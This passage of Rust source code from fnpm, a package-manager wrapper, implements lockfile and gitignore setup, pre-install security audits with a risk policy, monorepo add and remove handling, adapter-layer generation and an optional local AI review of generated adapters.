            .map(|(lockfile, _)| lockfile.clone())
    } else {
        None
    };

    // 4. Setup gitignore
    let gitignore_path = ".gitignore";
    let fnpm_entry = "/.fnpm";

    // All possible lockfiles
    let all_lockfiles = vec![
        "package-lock.json",
        "yarn.lock",
        "pnpm-lock.yaml",
        "bun.lockb",
        "bun.lock",
        "deno.lock",
    ];

    let mut entries = vec![fnpm_entry.to_string()];

    // If there's a target lockfile, ignore all others EXCEPT the target
    // If there's an existing lockfile that matches selected PM, ignore all others EXCEPT the existing one
    // Otherwise, ignore all lockfiles for the selected PM
    if let Some(ref target) = target_lockfile {
        // Ignore all lockfiles EXCEPT the target
        for lockfile in all_lockfiles {
            if lockfile != target {
                entries.push(lockfile.to_string());
            }
        }
    } else if let Some(ref existing) = existing_lockfile {
        // Ignore all lockfiles EXCEPT the existing one
        for lockfile in all_lockfiles {
            if lockfile != existing {
                entries.push(lockfile.to_string());
            }
        }
    } else {
        // No existing lockfile - ignore all lockfiles for the selected PM
        let lock_files = match selected.as_str() {
            "npm" => vec![],
            "yarn" => vec!["yarn.lock"],
            "pnpm" => vec!["pnpm-lock.yaml"],
            "bun" => vec!["bun.lockb", "bun.lock"],
            "deno" => vec!["deno.lock"],
            _ => vec![],
        };
        entries.extend(lock_files.iter().map(|f| f.to_string()));
    }

    if std::path::Path::new(gitignore_path).exists() {
        let mut content = fs::read_to_string(gitignore_path)?
            .lines()
            .map(|s| s.to_string())
            .collect::<Vec<String>>();

        for entry in entries {
            if !content.contains(&entry) {
                content.push(entry);
            }
        }
        fs::write(gitignore_path, content.join("\n") + "\n")?;
    } else {
        fs::write(gitignore_path, entries.join("\n") + "\n")?;
    }

    // 5. Save config
    let config = Config::new_with_lockfile(selected.to_string(), target_lockfile);
    config.save()?;

    // 6. Create hooks
    if !no_hooks {
        match HookManager::new(selected.clone()) {
            Ok(hook_manager) => {
                if let Err(e) = hook_manager.create_hooks() {
                    eprintln!("{} {}", "Warning: Failed to create hooks:".yellow(), e);
                    println!(
                        "{}",
                        "You can create hooks later with: fnpm hooks create".cyan()
                    );
                }
            }
            Err(e) => {
                eprintln!(
                    "{} {}",
                    "Warning: Failed to initialize hook manager:".yellow(),
                    e
                );
            }
        }
    } else {
        println!(
            "{}",
            "Hooks creation skipped. Use 'fnpm hooks create' to set them up later.".cyan()
        );
    }

    Ok(())
}

fn resolve_pm_selection(detection: &detector::PmDetection) -> Result<String> {
    let options = vec!["npm", "yarn", "pnpm", "bun", "deno"];

    // Check for consensus
    let mut evidence = Vec::new();
    let mut suggested_pm = None;

    // Lockfile evidence
    for (file, pm) in &detection.lockfiles {
        evidence.push(format!("Lockfile {} uses {}", file.bold(), pm.cyan()));
    }

    // Docker evidence
    if let Some(pm) = &detection.docker_pm {
        evidence.push(format!("Dockerfile uses {}", pm.cyan()));
        suggested_pm = Some(pm.clone());
    }

    // CI evidence
    if let Some(pm) = &detection.ci_pm {
        evidence.push(format!("CI/CD Config uses {}", pm.cyan()));
        suggested_pm = Some(pm.clone());
    }

    // If multiple lockfiles, assume conflict unless CI/Docker clarifies
    if detection.lockfiles.len() > 1 {
        println!(
            "\n{}",
            "⚠️  Conflict Detected: Multiple package managers found"
                .red()
                .bold()
        );
        for note in evidence {
            println!("   - {}", note);
        }

        if let Some(suggestion) = suggested_pm {
            println!(
                "\n{} Based on infrastructure config, suggesting: {}",
                "💡".yellow(),
                suggestion.green().bold()
            );

            // Move suggestion to top of list
            let mut sorted_options = options.clone();
            if let Some(pos) = sorted_options.iter().position(|x| x == &suggestion) {
                let val = sorted_options.remove(pos);
                sorted_options.insert(0, val);
            }

            return Ok(
                Select::new("Select package manager to standardize on:", sorted_options)
                    .with_starting_cursor(0)
                    .prompt()?
                    .to_string(),
            );
        }

        println!(
            "\n{}",
            "Please select which package manager you want to use as the single source of truth."
                .yellow()
        );
        println!(
            "{}",
            "Other lockfiles and node_modules will be removed.".red()
        );
    } else if let Some((_lockfile, pm)) = detection.lockfiles.first() {
        // Single lockfile found
        if let Some(suggested) = suggested_pm {
            if &suggested != pm {
                println!(
                    "\n{}",
                    "⚠️  Conflict Detected: Infrastructure mismatch"
                        .yellow()
                        .bold()
                );
                println!("   - Lockfile uses {}", pm.cyan());
                println!("   - Infrastructure uses {}", suggested.cyan());
            }
        }
    }

    // Default selection
    Select::new("Select your preferred package manager", options.to_vec())
        .prompt()
        .map(|s| s.to_string())
        .map_err(|e| anyhow!(e))
}

fn execute_install(package: String) -> Result<()> {
    // `fnpm install <pkg>` adds a package: send it through the audited path
    // instead of straight to the package manager.
    if !package.is_empty() {
        return execute_add(vec![package], AddOptions::default());
    }

    // Use load_or_default so fresh clones still get supply-chain protections
    // (ignore-scripts, minimum_release_age, block_exotic_subdeps) before the
    // user has run `fnpm setup`.
    let config = match Config::load() {
        Ok(c) => c,
        Err(_) => {
            // Fresh clone or no setup — detect from lockfile if possible, fall back to npm.
            let pm = detect_project_state()
                .ok()
                .and_then(|d| d.lockfiles.first().map(|(_, pm)| pm.clone()))
                .unwrap_or_else(|| "npm".to_string());
            output::warn(format!(
                "no .fnpm/config.json found — using defaults with detected manager: {pm}"
            ));
            Config::new(pm)
        }
    };

    let outcome = (|| -> Result<Decision> {
        let pm = create_package_manager(
            config.get_package_manager(),
            Some(config.global_cache_path.clone()),
        )?;
        pm.install(None)?;
        sync_target_lockfile(&config)?;
        Ok(Decision::Installed)
    })();

    if output::is_json() {
        let (decision, reason) = decision_of(&outcome);
        let ctx = ReportContext {
            command: "install",
            requested: &[],
            max_risk: RiskLevel::Low,
            interactive: output::is_interactive(),
            config: &config,
            source_root: None,
        };
        let mut report = report::build_report(&ctx, [], decision, reason, output::take_warnings());
        if decision == Decision::Installed {
            report.next_steps.push(
                "Lockfile dependencies are not audited by install: run `fnpm scan --json` to audit what is now in node_modules.".to_string(),
            );
        }
        report::print(&report);
    }
    outcome.map(|_| ())
}

fn execute_scan_installed(
    prod_only: bool,
    depth: Option<usize>,
    full_report: bool,
    save_report: Option<String>,
    max_risk: Option<RiskLevel>,
) -> Result<()> {
    let config = Config::load()?;
    let mut scan_depth = depth.unwrap_or_else(|| config.get_transitive_scan_depth());
    scan_depth = scan_depth.min(5); // cap to avoid huge traversals
    let policy = max_risk.unwrap_or(RiskLevel::Low);

    let include_dev_dependencies = !prod_only;
    let scanner = SecurityScanner::new(config.get_package_manager().to_string())?;
    let result = scanner.scan_installed_dependencies(include_dev_dependencies, scan_depth)?;

    if !output::is_json() {
        scanner.display_transitive_summary_with_options(&result, full_report);

        // Export a Markdown report to avoid overwhelming the terminal
        let timestamp = chrono::Local::now().format("%Y%m%d-%H%M%S");
        let markdown_filename = if let Some(ref filename) = save_report {
            let stem = Path::new(filename)
                .file_stem()
                .and_then(|s| s.to_str())
                .unwrap_or("fnpm-scan-report");
            format!("{}-{}.md", stem, timestamp)
        } else {
            format!("fnpm-scan-report-{}.md", timestamp)
        };
        scanner.export_transitive_to_markdown(&result, &markdown_filename)?;
    }

    if let Some(filename) = save_report {
        scanner.export_transitive_to_json(&result, &filename)?;
    }

    let blocking = report::blocking_packages(result.package_audits.values(), policy, &config);

    if output::is_json() {
        let cwd = std::env::current_dir().ok();
        let ctx = ReportContext {
            command: "scan",
            requested: &[],
            max_risk: policy,
            interactive: output::is_interactive(),
            config: &config,
            source_root: cwd.as_deref(),
        };
        let report = report::build_report(
            &ctx,
            result.package_audits.values(),
            Decision::Audited,
            None,
            output::take_warnings(),
        );
        report::print(&report);
    }

    // Only fail on risk when a policy was asked for explicitly (CI use).
    if max_risk.is_some() && !blocking.is_empty() {
        return Err(output::blocked(format!(
            "{} installed package(s) exceed the '{}' risk policy: {}",
            blocking.len(),
            policy.as_str(),
            blocking.join(", ")
        )));
    }
    Ok(())
}

/// Flags of `fnpm add` (and `fnpm install <pkg>`).
struct AddOptions {
    dev: bool,
    global: bool,
    no_audit: bool,
    full_report: bool,
    save_report: Option<String>,
    adapter: bool,
    /// Audit only; never run the package manager.
    dry_run: bool,
    /// Highest risk level accepted without review.
    max_risk: RiskLevel,
    /// Monorepo: the workspace packages to add to.
    filter: Vec<String>,
    /// Monorepo: add to the root's package.json from anywhere.
    workspace_root: bool,
}

impl Default for AddOptions {
    fn default() -> Self {
        Self {
            dev: false,
            global: false,
            no_audit: false,
            full_report: false,
            save_report: None,
            adapter: false,
            dry_run: false,
            max_risk: RiskLevel::Low,
            filter: Vec::new(),
            workspace_root: false,
        }
    }
}

/// Where a dependency change in a monorepo goes.
enum WorkspaceScope {
    /// `--workspace-root`: the root's own package.json.
    Root(Workspace),
    /// `--filter`, or the member the current directory is in.
    Members(Workspace, Vec<workspace_deps::Target>),
}

/// Is this `add` / `remove` aimed at workspace packages? `None` keeps the
/// single-project behavior (outside a monorepo, or at its root).
fn workspace_scope(filter: &[String], workspace_root: bool) -> Result<Option<WorkspaceScope>> {
    let cwd = std::env::current_dir()?;
    let explicit = !filter.is_empty() || workspace_root;
    let ws = match Workspace::find(&cwd) {
        Ok(Some(ws)) => ws,
        Ok(None) if explicit => {
            return Err(anyhow!(
                "--filter and --workspace-root need a monorepo: no workspaces in package.json, pnpm-workspace.yaml or deno.json, and no nx.json"
            ))
        }
        Ok(None) => return Ok(None),
        // A broken manifest in some parent directory must not break a
        // plain `fnpm add` in a project that is not a member.
        Err(e) if explicit => return Err(e),
        Err(_) => return Ok(None),
    };
    if workspace_root {
        return Ok(Some(WorkspaceScope::Root(ws)));
    }
    // An Nx integrated workspace declares every dependency in the root
    // package.json: a plain add/remove keeps working from any directory.
    if ws.is_nx() {
        if !filter.is_empty() {
            return Err(anyhow!(
                "--filter: this Nx workspace declares its dependencies in the root package.json, not per project; run without --filter (or with -w)"
            ));
        }
        return Ok(None);
    }
    Ok(workspace_deps::targets(&ws, filter, &cwd)?.map(|t| WorkspaceScope::Members(ws, t)))
}

/// The config a workspace change uses: the root's `.fnpm/config.json`, else
/// the current directory's, else the defaults with the workspace's package
/// manager. Later config reads (inside the package manager calls, which run
/// from the member's directory) are pointed at the same file.
fn workspace_config(ws: &Workspace) -> Config {
    let found = [ws.root.clone(), std::env::current_dir().unwrap_or_default()]
        .into_iter()
        .find_map(|dir| Config::load_from(&dir).ok().map(|c| (c, dir)));
    match found {
        Some((config, dir)) if !config.get_package_manager().is_empty() => {
            config::set_project_dir(Some(dir));
            config
        }
        _ => {
            let config = Config::new(task_runner::detect_manager(ws));
            config::set_project_dir(Some(ws.root.clone()));
            config
        }
    }
}

/// pnpm refuses to change the root's package.json without `-w`; the user
/// asked for exactly that (`--workspace-root`, or a filter that selects the
/// root), so pass it on as pnpm's own setting.
fn allow_root_changes() {
    std::env::set_var("npm_config_ignore_workspace_root_check", "true");
}

/// Make `dir` the current directory for the package manager calls that
/// follow, as a plain path: on Windows a canonical `\\?\C:\...` path would
/// reach npm as its working directory, which does not match the workspace
/// paths it resolves.
fn enter_dir(dir: &Path) -> Result<()> {
    std::env::set_current_dir(workspace_deps::plain_path(dir))?;
    Ok(())
}

/// Puts the process back in the directory it started in.
struct CwdGuard(std::path::PathBuf);

impl CwdGuard {
    fn new() -> Result<Self> {
        Ok(Self(std::env::current_dir()?))
    }
}

impl Drop for CwdGuard {
    fn drop(&mut self) {
        let _ = std::env::set_current_dir(&self.0);
    }
}

fn execute_add(packages: Vec<String>, opts: AddOptions) -> Result<()> {
    if opts.global {
        if !opts.filter.is_empty() || opts.workspace_root {
            return Err(anyhow!(
                "-g cannot be combined with --filter or --workspace-root"
            ));
        }
    } else {
        match workspace_scope(&opts.filter, opts.workspace_root)? {
            Some(WorkspaceScope::Members(ws, targets)) => {
                return execute_workspace_add(&ws, targets, packages, opts)
            }
            Some(WorkspaceScope::Root(ws)) => {
                let _guard = CwdGuard::new()?;
                enter_dir(&ws.root)?;
                allow_root_changes();
                return execute_add(
                    packages,
                    AddOptions {
                        workspace_root: false,
                        ..opts
                    },
                );
            }
            None => {}
        }
    }
    let config = Config::load()?;
    let interactive = output::is_interactive();
    let pm_name = config.get_package_manager().to_string();

    // Skip audit for global installs or if explicitly disabled
    let should_audit = !opts.global && !opts.no_audit && config.is_security_audit_enabled();
    if opts.no_audit {
        output::warn("security audit skipped (--no-audit): nothing was scanned");
    }

    let scanner = if should_audit {
        // Audit the same versions the real install will resolve.
        let sandbox_args =
            package_manager::release_age_args(&config, &pm_name, &pm_name).unwrap_or_default();
        Some(SecurityScanner::new(pm_name.clone())?.with_sandbox_install_args(sandbox_args))
    } else {
        None
    };

    let mut audits: Vec<PackageAudit> = Vec::new();
    let outcome = run_add(
        &config,
        &packages,
        &opts,
        interactive,
        scanner.as_ref(),
        &mut audits,
    );

    if output::is_json() {
        let (decision, reason) = decision_of(&outcome);
        let ctx = ReportContext {
            command: "add",
            requested: &packages,
            max_risk: opts.max_risk,
            interactive,
            config: &config,
            source_root: scanner.as_ref().map(|s| s.sandbox_dir()),
        };
        let report = report::build_report(
            &ctx,
            audits.iter(),
            decision,
            reason,
            output::take_warnings(),
        );
        report::print(&report);
    }

    outcome.map(|_| ())
}

/// `fnpm add` aimed at workspace packages: registry packages are audited once,
/// then added by the package manager from each member's directory;
/// workspace packages are linked in the member's package.json.
fn execute_workspace_add(
    ws: &Workspace,
    mut targets: Vec<workspace_deps::Target>,
    packages: Vec<String>,
    opts: AddOptions,
) -> Result<()> {
    let config = workspace_config(ws);
    let result = workspace_add(ws, &config, &mut targets, &packages, &opts);
    config::set_project_dir(None);
    let (outcome, audits) = result;

    if output::is_json() {
        let (decision, reason) = decision_of(&outcome);
        let ctx = ReportContext {
            command: "add",
            requested: &packages,
            max_risk: opts.max_risk,
            interactive: output::is_interactive(),
            config: &config,
            source_root: None,
        };
        let mut report = report::build_report(
            &ctx,
            audits.iter(),
            decision,
            reason,
            output::take_warnings(),
        );
        report.targets = Some(targets);
        report::print(&report);
    }
    outcome.map(|_| ())
}

fn workspace_add(
    ws: &Workspace,
    config: &Config,
    targets: &mut [workspace_deps::Target],
    packages: &[String],
    opts: &AddOptions,
) -> (Result<Decision>, Vec<PackageAudit>) {
    let mut audits = Vec::new();
    let outcome = (|| -> Result<Decision> {
        let interactive = output::is_interactive();
        let manager = config.get_package_manager().to_string();
        let (registry, linked) = workspace_deps::split_requested(ws, packages);
        for t in targets.iter() {
            if linked.iter().any(|(name, _)| *name == t.name) {
                return Err(anyhow!("{} cannot depend on itself", t.name));
            }
        }
        let links = if linked.is_empty() {
            Vec::new()
        } else {
            let range =
                workspace_deps::link_range(&manager, manager == "yarn" && is_yarn_classic())?;
            linked
                .iter()
                .map(|(name, spec)| {
                    Ok((
                        name.clone(),
                        workspace_deps::link_spec(spec.as_deref(), range)?,
                    ))
                })
                .collect::<Result<Vec<_>>>()?
        };

        if opts.no_audit {
            output::warn("security audit skipped (--no-audit): nothing was scanned");
        }
        package_manager::check_requested_specifiers(config, &registry)?;
        if !registry.is_empty() && !opts.no_audit && config.is_security_audit_enabled() {
            let sandbox_args =
                package_manager::release_age_args(config, &manager, &manager).unwrap_or_default();
            let scanner =
                SecurityScanner::new(manager.clone())?.with_sandbox_install_args(sandbox_args);
            audit_before_install(config, &registry, opts, interactive, &scanner, &mut audits)?;
        }

        let names: Vec<&str> = targets.iter().map(|t| t.name.as_str()).collect();
        if opts.dry_run {
            say!(
                "{} --dry-run: nothing was installed (would add {} to {})",
                "ℹ️ ".cyan(),
                packages.join(" "),
                names.join(", ")
            );
            return Ok(Decision::Audited);
        }

        let pm = create_package_manager(&manager, Some(config.global_cache_path.clone()))?;
        let section = if opts.dev {
            "devDependencies"
        } else {
            "dependencies"
        };
        let _guard = CwdGuard::new()?;
        for t in targets.iter_mut() {
            if !links.is_empty() {
                t.linked = workspace_deps::write_dependencies(
                    &t.dir.join("package.json"),
                    section,
                    &links,
                )?;
                if !t.linked.is_empty() {
                    say!(
                        "{} {} → {} ({})",
                        "fnpm: linked".cyan().bold(),
                        t.name.bright_white(),
                        t.linked.join(", "),
                        section
                    );
                }
            }
            if !registry.is_empty() {
                say!(
                    "{} {} to {} ({})",
                    "fnpm: adding".cyan().bold(),
                    registry.join(" "),
                    t.name.bright_white(),
                    t.path
                );
                if t.path == "." {
                    allow_root_changes();
                }
                enter_dir(&t.dir)?;
                pm.add(registry.clone(), opts.dev, false)?;
            }
        }
        enter_dir(&ws.root)?;
        if registry.is_empty() && targets.iter().any(|t| !t.linked.is_empty()) {
            pm.install(None)?;
        }
        sync_target_lockfile(config)?;
        Ok(Decision::Installed)
    })();
    (outcome, audits)
}

/// Map a command outcome to the report's decision and reason.
fn decision_of(outcome: &Result<Decision>) -> (Decision, Option<String>) {
    match outcome {
        Ok(decision) => (*decision, None),
        Err(e) if output::is_blocked(e) => (Decision::Blocked, Some(e.to_string())),
        Err(e) if e.to_string() == "Installation cancelled by user" => {
            (Decision::Blocked, Some(e.to_string()))
        }
        Err(e) => (Decision::Failed, Some(format!("{e:#}"))),
    }
}

fn run_add(
    config: &Config,
    packages: &[String],
    opts: &AddOptions,
    interactive: bool,
    scanner: Option<&SecurityScanner>,
    audits: &mut Vec<PackageAudit>,
) -> Result<Decision> {
    // Before any download: a git/URL/file source would otherwise be fetched
    // into the audit sandbox.
    package_manager::check_requested_specifiers(config, packages)?;

    if let Some(scanner) = scanner {
        audit_before_install(config, packages, opts, interactive, scanner, audits)?;
    }

    if opts.dry_run {
        if !output::is_json() {
            say!("{}", "ℹ️  --dry-run: nothing was installed".cyan());
        }
        return Ok(Decision::Audited);
    }

    // Only proceed with installation if audit passed (or was skipped)
    let pm = create_package_manager(
        config.get_package_manager(),
        Some(config.global_cache_path.clone()),
    )?;
    pm.add(packages.to_vec(), opts.dev, opts.global)?;

    // Sync target lockfile if configured and not installing globally
    if !opts.global {
        sync_target_lockfile(config)?;
        offer_adapter_layer(config, packages, opts.adapter, interactive);
    }
    Ok(Decision::Installed)
}

/// Audit every requested package (with its dependency tree up to the
/// configured depth) and apply the risk policy. Interactive sessions are
/// asked; anything else is blocked when the policy is exceeded.
fn audit_before_install(
    config: &Config,
    packages: &[String],
    opts: &AddOptions,
    interactive: bool,
    scanner: &SecurityScanner,
    audits: &mut Vec<PackageAudit>,
) -> Result<()> {
    let human = !output::is_json();
    let transitive_depth = config.get_transitive_scan_depth();

    for package in packages {
        if human {
            say!(
                "\n{} {}",
                "🔐 Security check for:".bright_cyan().bold(),
                package.bright_white()
            );
        }
        let report_file = opts.save_report.as_ref().map(|filename| {
            if packages.len() > 1 {
                format!("{}-{}", package.replace(['/', '@'], "-"), filename)
            } else {
                filename.clone()
            }
        });

        if transitive_depth > 0 {
            if human {
                say!(
                    "   {} {} {}",
                    "Scanning depth:".bright_black(),
                    transitive_depth.to_string().bright_white(),
                    "(includes transitive dependencies)".bright_black()
                );
            }
            match scanner.scan_transitive_dependencies(package, transitive_depth) {
                Ok(result) => {
                    if human {
                        scanner.display_transitive_summary_with_options(&result, opts.full_report);
                        scanner.display_main_package_from_transitive(
                            &result,
                            package,
                            opts.full_report,
                        );
                    }
                    if let Some(file) = &report_file {
                        if let Err(e) = scanner.export_transitive_to_json(&result, file) {
                            output::warn(format!("failed to save report: {e}"));
                        }
                    }
                    audits.extend(result.package_audits.into_values());
                }
                Err(e) => handle_scan_failure(package, e, interactive)?,
            }
        } else {
            match scanner.audit_package(package) {
                Ok(audit) => {
                    if human {
                        scanner.display_audit_report_with_options(&audit, opts.full_report);
                    }
                    if let Some(file) = &report_file {
                        if let Err(e) = scanner.export_audit_to_json(&audit, file) {
                            output::warn(format!("failed to save report: {e}"));
                        }
                    }
                    audits.push(audit);
                }
                Err(e) => handle_scan_failure(package, e, interactive)?,
            }
        }
    }

    let blocking = report::blocking_packages(audits.iter(), opts.max_risk, config);
    let exceptions = audits
        .iter()
        .filter(|a| a.risk_level > opts.max_risk)
        .count()
        - blocking.len();

    if blocking.is_empty() {
        if human {
            let note = if exceptions > 0 {
                format!(" ({exceptions} reviewed exception(s) applied via fnpm allow)")
            } else {
                String::new()
            };
            say!(
                "\n{}{}",
                "✅ Security audit passed - proceeding".green().bold(),
                note.bright_black()
            );
        }
        return Ok(());
    }

    let worst = audits
        .iter()
        .map(|a| a.risk_level)
        .max()
        .unwrap_or(RiskLevel::Safe);

    if interactive {
        use inquire::Confirm;
        let message = format!(
            "{} package(s) above the '{}' risk policy ({}). Continue anyway?",
            blocking.len(),
            opts.max_risk.as_str(),
            blocking.join(", ")
        );
        let proceed = Confirm::new(&message)
            .with_default(worst < RiskLevel::High)
            .with_help_message("Non-interactive runs block instead; reviewed packages can be allowed with `fnpm allow`")
            .prompt()
            .map_err(|e| anyhow!(e))?;
        if !proceed {
            return Err(anyhow!("Installation cancelled by user"));
        }
        say!(
            "\n{}",
            "⚠️  Proceeding with installation (risks acknowledged by user)"
                .yellow()
                .bold()
        );
        return Ok(());
    }

    Err(output::blocked(format!(
        "{} package(s) exceed the '{}' risk policy: {}. Review the findings, then `fnpm allow <pkg>@<version> --reason \"...\"` or raise --max-risk.",
        blocking.len(),
        opts.max_risk.as_str(),
        blocking.join(", ")
    )))
}

/// The audit itself failed (sandbox install error, registry down...).
/// A person can decide to go ahead; an unattended run must not install code
/// nobody looked at.
fn handle_scan_failure(package: &str, err: anyhow::Error, interactive: bool) -> Result<()> {
    if interactive {
        eprintln!(
            "{} {}",
            "⚠️  Warning: Failed to audit package:".yellow(),
            err
        );
        eprintln!("{}", "   Proceeding with installation...".yellow());
        return Ok(());
    }
    Err(output::blocked(format!(
        "could not audit {package}: {err:#}. Refusing to install unaudited code without a prompt (use --no-audit to skip the audit explicitly)."
    )))
}

/// After a successful install, generate anti-corruption barrel adapters.
/// With `forced` (--adapter flag) they are created directly; otherwise the
/// user is asked per package if the config enables the prompt. Failures here
/// never fail the install — the package is already on disk.
fn offer_adapter_layer(config: &Config, packages: &[String], forced: bool, interactive: bool) {
    for spec in packages {
        let package_name = adapter::package_name_from_spec(spec);

        let create = forced
            || (interactive && config.is_adapter_prompt_enabled() && {
                use inquire::Confirm;
                Confirm::new(&format!(
                    "Create anti-corruption layer (barrel adapter) for '{package_name}'?"
                ))
                .with_default(false)
                .with_help_message(
                    "Your code imports through one swap point instead of the package directly",
                )
                .prompt()
                // Non-interactive session (e.g. CI): skip silently
                .unwrap_or(false)
            });

        if !create {
            continue;
        }

        match adapter::generate_barrel(Path::new("."), config.get_adapter_dir(), spec) {
            Ok(adapter::BarrelOutcome::Created(path)) => {
                say!(
                    "{} {}",
                    "🧱 Adapter created:".bright_green().bold(),
                    path.display().to_string().bright_white()
                );
                say!(
                    "   {} {}",
                    "Import from it instead of".bright_black(),
                    format!("'{package_name}'").bright_white()
                );
            }
            Ok(adapter::BarrelOutcome::AlreadyExists(path)) => {
                say!(
                    "{} {}",
                    "🧱 Adapter already exists (left untouched):".yellow(),
                    path.display().to_string().bright_white()
                );
            }
            Err(e) => {
                eprintln!(
                    "{} {}",
                    "⚠️  Failed to create adapter:".yellow(),
                    e.to_string().bright_black()
                );
            }
        }
    }
}

/// `fnpm adapt <pkg>`: scan how the project uses a package and generate a
/// port + adapter for it. With `--json`, stdout carries one `fnpm/v1`
/// document (also on failure, with `ok: false`); the human text goes to stderr.
fn execute_adapt(package_spec: &str, ai_requested: bool) -> Result<()> {
    let result = adapt_layer(package_spec, ai_requested);
    if output::is_json() {
        let doc = match &result {
            Ok(doc) => doc.clone(),
            Err(e) => serde_json::json!({
                "schema": report::SCHEMA,
                "command": "adapt",
                "ok": false,
                "package": adapter::package_name_from_spec(package_spec),
                "error": format!("{e:#}"),
            }),
        };
        println!("{}", serde_json::to_string_pretty(&doc)?);
    }
    result.map(|_| ())
}

/// A path under the project root for the JSON document: relative, with `/`
/// separators on every platform (`src/x.ts`, also on Windows).
fn project_relative(path: &Path) -> String {
    path.strip_prefix(".")
        .unwrap_or(path)
        .components()
        .map(|c| c.as_os_str().to_string_lossy())
        .collect::<Vec<_>>()
        .join("/")
}

/// What to do with a freshly generated layer. The same review the optional
/// Ollama step asks for, so an agent driving fnpm can do it itself.
fn adapt_next_steps(package_name: &str, layer: &adapt::GeneratedLayer) -> Vec<String> {
    let adapter = project_relative(&layer.adapter_path);
    let module_dir = layer
        .index_path
        .parent()
        .map(project_relative)
        .unwrap_or_default();
    let mut steps = Vec::new();
    match &layer.port_path {
        Some(port) => {
            let port = project_relative(port);
            steps.push(format!(
                "Read {port} and {adapter}: they mirror the package API one-to-one"
            ));
            steps.push(format!(
                "Reshape {port} toward the project's domain: domain names for the port and its members; merge, split or hide members for cohesion; replace '{package_name}' types with the project's own"
            ));
        }
        None => {
            steps.push(format!(
                "Read {adapter}: the adapter object is the boundary and mirrors the package API one-to-one"
            ));
            steps.push(format!(
                "Reshape {adapter} toward the project's domain: domain names for its members; merge, split or hide members for cohesion"
            ));
        }
    }
    steps.push(format!(
        "Point the files in importing_files at {module_dir} instead of '{package_name}'"
    ));
    steps
}

fn adapt_layer(package_spec: &str, ai_requested: bool) -> Result<serde_json::Value> {
    let config = Config::load()?;
    let adapter_dir = config.get_adapter_dir();
    let package_name = adapter::package_name_from_spec(package_spec);
    let root = Path::new(".");

    say!(
        "{} {}",
        "🔍 Scanning project for usage of".bright_cyan().bold(),
        format!("'{package_name}'").bright_white()
    );

    let report = adapt::scan_usage(root, adapter_dir, package_name)?;

    say!(
        "   {} {} {}",
        "Files scanned:".bright_black(),
        report.files_scanned.to_string().bright_white(),
        format!("({} import the package)", report.importing_files.len()).bright_black()
    );

    let mut doc = serde_json::json!({
        "schema": report::SCHEMA,
        "command": "adapt",
        "ok": true,
        "package": package_name,
        "adapter_dir": adapter_dir,
        "files_scanned": report.files_scanned,
        "importing_files": report
            .importing_files
            .iter()
            .map(|p| project_relative(p))
            .collect::<Vec<_>>(),
        "usage": {
            "default_called": report.default_called,
            "default_members": report.default_members,
            "named_members": report.named_members,
        },
        "generated": null,
        "ai_review": null,
        "next_steps": [],
    });

    if !report.has_usage() {
        doc["next_steps"] = serde_json::json!([format!(
            "Import '{package_name}' in the project's source files, then run fnpm adapt again"
        )]);
        say!(
            "\n{}",
            format!(
                "No usage found. Import '{package_name}' in your source files (the scan reads your code, not node_modules), then re-run 'fnpm adapt'."
            )
            .yellow()
        );
        return Ok(doc);
    }

    if report.default_called {
        say!(
            "   {}",
            "Package is called directly as a function".bright_black()
        );
    }
    if !report.default_members.is_empty() {
        say!(
            "   {} {}",
            "Default export members:".bright_black(),
            report
                .default_members
                .iter()
                .cloned()
                .collect::<Vec<_>>()
                .join(", ")
                .bright_white()
        );
    }
    if !report.named_members.is_empty() {
        say!(
            "   {} {}",
            "Named exports:".bright_black(),
            report
                .named_members
                .iter()
                .cloned()
                .collect::<Vec<_>>()
                .join(", ")
                .bright_white()
        );
    }

    let layer = adapt::generate_port_and_adapter(root, adapter_dir, package_spec, &report)?;
    doc["generated"] = serde_json::json!({
        "port": layer.port_path.as_deref().map(project_relative),
        "adapter": project_relative(&layer.adapter_path),
        "index": project_relative(&layer.index_path),
    });
    doc["next_steps"] = serde_json::json!(adapt_next_steps(package_name, &layer));

    say!(
        "\n{}",
        "🧱 Anti-corruption layer created:".bright_green().bold()
    );
    if let Some(port) = &layer.port_path {
        say!("   {}", port.display().to_string().bright_white());
    }
    say!(
        "   {}",
        layer.adapter_path.display().to_string().bright_white()
    );
    say!(
        "   {}",
        layer.index_path.display().to_string().bright_white()
    );

    say!(
        "\n{}",
        "Next step: import from the adapter directory instead of the package,".bright_black()
    );
    say!(
        "{}",
        "then reshape the port toward your domain (rename members, own types).".bright_black()
    );

    if !report.importing_files.is_empty() {
        say!(
            "\n{}",
            "Files currently importing the package directly:".bright_black()
        );
        for file in report.importing_files.iter().take(20) {
            say!("   {}", file.display().to_string().bright_white());
        }
        if report.importing_files.len() > 20 {
            say!(
                "   {} more...",
                (report.importing_files.len() - 20)
                    .to_string()
                    .bright_black()
            );
        }
    }

    if ai_requested || config.get_ai().enabled {
        doc["ai_review"] = run_ai_review(&config, package_name, &layer);
    }

    Ok(doc)
}

/// Review the generated layer with the configured local model. Advisory
/// only: any failure is reported as a warning and never fails the command.
/// Returns the outcome for the JSON document.
fn run_ai_review(
    config: &Config,
    package_name: &str,
    layer: &adapt::GeneratedLayer,
) -> serde_json::Value {
    let ai = config.get_ai();

    let mut files = Vec::new();
    for path in [
        layer.port_path.as_deref(),
        Some(layer.adapter_path.as_path()),
    ]
    .into_iter()
    .flatten()
    {
        if let Ok(contents) = fs::read_to_string(path) {
            files.push(ai_review::ReviewFile { path, contents });
        }
    }

    say!(
        "\n{} {}",
        "🤖 Asking".bright_cyan().bold(),
        format!("{} ({}) for an advisory review...", ai.model, ai.url).bright_white()
    );

    match ai_review::review_layer(ai, package_name, &files) {
        Ok(review) => {
            say!(
                "\n{}",
                "AI suggestions (advisory only):".bright_green().bold()
            );
            for line in review.lines() {
                say!("   {line}");
            }
            serde_json::json!({ "status": "ok", "model": ai.model, "suggestions": review })
        }
        Err(e) => {
            say!("   {} {}", "⚠️  AI review skipped:".yellow(), e);
            say!(
                "   {}",
                format!(
                    "Is Ollama running? Try: ollama serve && ollama pull {}",
                    ai.model
                )
                .bright_black()
            );
            serde_json::json!({ "status": "skipped", "model": ai.model, "error": format!("{e:#}") })
        }
    }
}

fn execute_remove(packages: Vec<String>, filter: Vec<String>, workspace_root: bool) -> Result<()> {
    match workspace_scope(&filter, workspace_root)? {
        Some(WorkspaceScope::Members(ws, targets)) => {
            let config = workspace_config(&ws);
            let result = workspace_remove(&ws, &config, &targets, &packages);
            config::set_project_dir(None);
            return result;
        }
        Some(WorkspaceScope::Root(ws)) => {
            let _guard = CwdGuard::new()?;
            enter_dir(&ws.root)?;
            allow_root_changes();
            return execute_remove(packages, Vec::new(), false);
        }
        None => {}
    }
